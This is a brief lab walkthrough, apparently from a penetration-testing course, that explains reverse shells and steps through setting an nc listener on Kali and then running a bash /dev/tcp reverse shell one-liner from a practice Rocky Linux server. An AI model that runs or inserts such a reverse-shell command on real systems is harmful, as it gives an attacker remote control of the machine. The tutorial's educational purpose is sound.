# Reverse Shells
A reverse shell occurs when we convince the target to connect to the attacker. This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules. Even so, Windows 10 will present us with a problem. 

### Bash Reverse Shell on Linux
In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali. The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on. Some exercises will leverage our previously exploited systems.
1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials: `ssh first.last@10.0.17.200`
2. Determine your DHCP address for your kali vm's eth0: `ip a`
> NOTE: Just open a new instance of cmd and use the command in that instead of exiting the ssh session
3. On Kali, create an nc listener on 4449/tcp: `nc -nlvp 4449`
4. On Rocky use a native bash reverse shell to connect back to your listener: `/bin/bash -i >& /dev/tcp/10.0.17.82/4449 0>&1`
